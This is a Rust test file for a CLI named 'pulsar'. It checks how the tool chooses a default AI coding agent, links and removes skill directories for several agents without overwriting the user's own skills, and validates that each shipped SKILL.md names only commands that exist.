fn agent_default_the_only_one_installed_else_the_one_chosen_else_it_asks() {
    let Some(t) = crash_case() else { return };
    assert_ne!(t.run(&["agent", "default"]).status, 0);
    t.fake_agent("claude");
    assert_eq!(t.run(&["agent", "default"]).output, "claude");
    t.fake_agent("codex");
    let o = t.run(&["agent", "ask", "hello"]);
    assert_ne!(o.status, 0);
    assert!(glob("*no agent chosen*claude codex*", &o.output), "{}", o.output);
    assert_eq!(t.run(&["agent", "default", "codex"]).status, 0);
    assert_eq!(t.run(&["agent", "default"]).output, "codex");
    let o = t.run(&["agent", "default", "agy"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "not installed"));
}

fn skills() -> String {
    repo().join("system_files/usr/share/pulsar/skills").to_string_lossy().into_owned()
}

// agent add links each skill where that agent reads skills, and remove takes back only those
#[test]
fn agent_add_links_each_skill_where_that_agent_reads_skills_and_remove_takes_back_only_those() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    for a in ["claude", "codex", "gemini", "agy", "opencode"] {
        t.run(&["agent", "add", a]);
    }
    let theme = format!("{}/pulsar-theme", skills());
    assert_eq!(readlink(&format!("{home}/.claude/skills/pulsar-theme")), theme);
    assert_eq!(readlink(&format!("{home}/.agents/skills/pulsar-theme")), theme);
    assert!(!std::path::Path::new(&format!("{home}/.codex/skills/pulsar-theme")).exists());
    assert_eq!(readlink(&format!("{home}/.gemini/skills/pulsar-theme")), theme);
    assert_eq!(readlink(&format!("{home}/.gemini/config/skills/pulsar-theme")), theme);
    assert_eq!(readlink(&format!("{home}/.config/opencode/skills/pulsar-theme")), theme);
    // the user's own skill beside it survives the remove
    fs::create_dir_all(format!("{home}/.claude/skills/mine")).unwrap();
    t.run(&["agent", "remove", "claude"]);
    assert!(!std::path::Path::new(&format!("{home}/.claude/skills/pulsar-theme")).exists());
    assert!(std::path::Path::new(&format!("{home}/.claude/skills/mine")).is_dir());
}

// agent add never replaces a skill of the user's with the same name
#[test]
fn agent_add_never_replaces_a_skill_of_the_users_with_the_same_name() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    fs::create_dir_all(format!("{home}/.agents/skills/pulsar-theme")).unwrap();
    fs::write(format!("{home}/.agents/skills/pulsar-theme/SKILL.md"), "mine\n").unwrap();
    let o = t.run(&["agent", "add", "codex"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "already exists; left alone"));
    assert_eq!(read(std::path::Path::new(&format!("{home}/.agents/skills/pulsar-theme/SKILL.md"))), "mine\n");
}

/// The words after each "pulsar <prefix>" in the text
fn pulsar_words(text: &str, prefix: &str) -> Vec<String> {
    let mut out = Vec::new();
    for line in text.split('\n') {
        let mut rest = line;
        let key = format!("pulsar {prefix}");
        while let Some(i) = rest.find(&key) {
            let s = &rest[i + key.len()..];
            let v: String = s.chars().take_while(|c| c.is_ascii_lowercase() || *c == '-').collect();
            if !v.is_empty() {
                out.push(v.clone());
            }
            rest = &s[v.len()..];
        }
    }
    out.sort();
    out.dedup();
    out
}

// every shipped skill is well formed and names only commands that exist
#[test]
fn every_shipped_skill_is_well_formed_and_names_only_commands_that_exist() {
    // the engine's commands: the variants of clap's enum in its args.rs,
    // named as clap names them (BgNext is bg-next)
    let args = read(&repo().join("rust/pulsar-theme/src/args.rs"));
    let engine: Vec<String> = args
        .split("pub enum Cmd {")
        .nth(1)
        .expect("the engine's commands")
        .split("\n}\n")
        .next()
        .unwrap()
        .lines()
        .filter_map(|l| l.strip_prefix("    "))
        .filter(|l| l.starts_with(|c: char| c.is_ascii_uppercase()))
        .map(|l| {
            let name: String = l.chars().take_while(|c| c.is_ascii_alphanumeric()).collect();
            let mut out = String::new();
            for c in name.chars() {
                if c.is_ascii_uppercase() && !out.is_empty() {
                    out.push('-');
                }
                out.push(c.to_ascii_lowercase());
            }
            out
        })
        .collect();
    assert!(engine.iter().any(|c| c == "bg-next") && engine.len() >= 15, "{engine:?}");
    let mut dirs: Vec<_> = fs::read_dir(skills()).unwrap().filter_map(|e| e.ok()).filter(|e| e.path().is_dir()).map(|e| e.path()).collect();
    dirs.sort();
    for d in dirs {
        let md = read(&d.join("SKILL.md"));
        let base = d.file_name().unwrap().to_string_lossy().into_owned();
        assert_eq!(md.split('\n').next(), Some("---"), "{}: no frontmatter", d.display());
        let name = md.split('\n').find_map(|l| l.strip_prefix("name: ")).map(|n| n.split_whitespace().next().unwrap_or("").to_string());
        assert_eq!(name.as_deref(), Some(base.as_str()), "{}: name is not the folder's", d.display());
        assert!(
            md.split('\n').any(|l| l.strip_prefix("description: ").map(|r| r.chars().count() >= 40).unwrap_or(false)),
            "{}: description too thin to route on",
            d.display()
        );
        for v in pulsar_words(&md, "") {
            // theme is routed before the dispatch table, to the engine
            if v == "theme" {
                continue;
            }
            assert!(dispatched(&v), "{} names 'pulsar {v}', which main() does not dispatch", d.display());
        }
        for v in pulsar_words(&md, "theme ") {
            assert!(engine.contains(&v), "{} names 'pulsar theme {v}', which the engine does not have", d.display());
        }
    }
}

// The cases after the 240th, in modules of their own (tests/pulsar/).
#[path = "pulsar/sandbox.rs"]
mod sandbox;
#[path = "pulsar/tmux.rs"]
mod tmux;
#[path = "pulsar/agents.rs"]
mod agents;
#[path = "pulsar/sessions.rs"]
mod sessions;
#[path = "pulsar/machines.rs"]
mod machines;
#[path = "pulsar/waiting.rs"]
mod waiting;
